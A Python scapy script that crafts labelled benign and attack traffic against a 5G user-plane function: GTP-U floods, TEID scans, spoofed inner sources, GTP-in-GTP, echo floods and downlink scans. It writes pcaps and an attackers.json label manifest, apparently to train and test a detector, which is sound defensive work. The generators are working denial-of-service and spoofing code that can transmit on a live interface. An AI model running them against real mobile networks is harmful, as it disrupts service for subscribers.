#!/usr/bin/env python3
"""GTP-U / N6 attack and benign traffic for the 5GDAD-UPF (scapy). Writes a manifest (attackers.json) that is the
ONLY label source for training/evaluation (traffic generator ground truth, never detector output).

Scenarios (each maps to a UPF guard or to the CNN):
  benign        UEs with valid TEIDs, mixed TCP/UDP flows (needs --sessions)
  gtpu_flood    one or more UEs flood an N6 server through their valid tunnel     -> QER meter, LUT, CNN
  teid_scan     G-PDUs with random TEIDs                                          -> unknown-TEID drop
  ue_spoof      valid TEID, random inner sources                                  -> anti-spoofing (PDR key)
  gtp_in_gtp    inner UDP/2152 packet inside a valid tunnel                       -> GTP-in-GTP drop
  echo_flood    GTP-U echo-request flood to the UPF N3 address                    -> echo policer
  dl_flood      N6 host floods one UE address (downlink)                          -> QER meter, LUT, CNN
  dl_scan       N6 host scans the UE pool                                         -> unknown-UE drop

python traffic/gtpu_attacks.py --iface IFACE --scenario gtpu_flood --sessions config/example_upf.json --count 100000 --out run1/
"""
import argparse
import ipaddress
import json
import os
import random
import time

from scapy.all import IP, TCP, UDP, Ether, Raw, sendp, wrpcap
from scapy.contrib.gtp import GTP_U_Header, GTPPDUSessionContainer, GTPEchoRequest, GTPHeader


def gpdu(n3, gnb, teid, inner, qfi=9):
    return (IP(src=gnb, dst=n3) / UDP(sport=2152, dport=2152) /
            GTP_U_Header(teid=teid, gtp_type=255, E=1, next_ex=0x85) / GTPPDUSessionContainer(type=1, QFI=qfi) / inner)


def build(sc, cfg, count, rate_hint=0, seed=1, sessions=None):
    n3 = cfg['n3_addresses'][0]; S = sessions or cfg['sessions']; victim = cfg.get('n6_victim', '203.0.113.10')
    pool = ipaddress.IPv4Network(cfg.get('ue_pool', '10.45.0.0/16'))
    pk, att = [], {'inner_src': [], 'teid': [], 'n6_src': [], 'scenario': sc}
    rnd = random.Random(seed)
    for i in range(count):
        s = S[i % len(S)]
        if sc == 'benign':
            l4 = TCP(sport=rnd.randint(1024, 65535), dport=rnd.choice([80, 443]), flags='S' if i % 10 == 0 else 'A') \
                if i % 2 else UDP(sport=rnd.randint(1024, 65535), dport=rnd.choice([53, 443, 5001]))
            p = gpdu(n3, s['gnb_ip'], s['teid_ul'], IP(src=s['ue_ip'], dst=victim) / l4 / Raw(b'x' * rnd.randint(20, 1200)))
        elif sc == 'gtpu_flood':
            p = gpdu(n3, s['gnb_ip'], s['teid_ul'], IP(src=s['ue_ip'], dst=victim) / UDP(sport=rnd.randint(1024, 65535), dport=80) / Raw(b'\0' * 18))
            att['inner_src'].append(s['ue_ip']); att['teid'].append(s['teid_ul'])
        elif sc == 'teid_scan':
            t = rnd.getrandbits(32)
            p = gpdu(n3, s['gnb_ip'], t, IP(src=s['ue_ip'], dst=victim) / UDP(dport=80) / Raw(b'\0' * 18)); att['teid'].append(t)
        elif sc == 'ue_spoof':
            src = str(ipaddress.IPv4Address(rnd.getrandbits(32)))
            p = gpdu(n3, s['gnb_ip'], s['teid_ul'], IP(src=src, dst=victim) / UDP(dport=80) / Raw(b'\0' * 18)); att['inner_src'].append(src)
        elif sc == 'gtp_in_gtp':
            inner = IP(src=s['ue_ip'], dst=n3) / UDP(sport=2152, dport=2152) / GTP_U_Header(teid=rnd.getrandbits(32), gtp_type=255) / IP(dst=victim) / UDP(dport=80)
            p = gpdu(n3, s['gnb_ip'], s['teid_ul'], inner); att['inner_src'].append(s['ue_ip']); att['teid'].append(s['teid_ul'])
        elif sc == 'echo_flood':
            p = IP(src=s['gnb_ip'], dst=n3) / UDP(sport=2152, dport=2152) / GTPHeader(gtp_type=1, teid=0) / GTPEchoRequest()
            att['n6_src'].append(s['gnb_ip'])
        elif sc == 'dl_flood':
            p = IP(src=cfg.get('n6_attacker', '198.51.100.66'), dst=s['ue_ip']) / UDP(sport=rnd.randint(1024, 65535), dport=5001) / Raw(b'\0' * 18)
            att['n6_src'].append(cfg.get('n6_attacker', '198.51.100.66'))
        elif sc == 'dl_scan':
            dst = str(pool.network_address + rnd.randrange(pool.num_addresses))
            p = IP(src=cfg.get('n6_attacker', '198.51.100.66'), dst=dst) / TCP(dport=rnd.choice([22, 23, 80, 445]), flags='S')
            att['n6_src'].append(cfg.get('n6_attacker', '198.51.100.66'))
        else:
            raise SystemExit(f'unknown scenario {sc}')
        pk.append(Ether(dst=cfg.get('upf_mac', '00:00:00:00:00:01')) / p)
    for k in ('inner_src', 'teid', 'n6_src'):
        att[k] = sorted(set(att[k]))
    return pk, att


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--scenario', required=True); ap.add_argument('--sessions', required=True)
    ap.add_argument('--count', type=int, default=10000); ap.add_argument('--out', required=True)
    ap.add_argument('--iface', help='send on this interface; without it only the pcap is written')
    ap.add_argument('--pps', type=float, default=0, help='0 = as fast as scapy can; use tcpreplay/TRex for line rate')
    a = ap.parse_args()
    os.makedirs(a.out, exist_ok=True)
    cfg = json.load(open(a.sessions))
    pk, att = build(a.scenario, cfg, a.count, a.pps)
    pcap = os.path.join(a.out, f'{a.scenario}.pcap'); wrpcap(pcap, pk)
    att.update(count=len(pk), pcap=pcap, generated_at=time.time())
    json.dump(att, open(os.path.join(a.out, 'attackers.json'), 'w'), indent=1)
    if a.iface:
        t0 = time.time(); sendp(pk, iface=a.iface, inter=(1 / a.pps if a.pps else 0), verbose=False)
        att.update(sent_start=t0, sent_end=time.time()); json.dump(att, open(os.path.join(a.out, 'attackers.json'), 'w'), indent=1)
    print(json.dumps({k: (len(v) if isinstance(v, list) else v) for k, v in att.items()}))


if __name__ == '__main__':
    main()
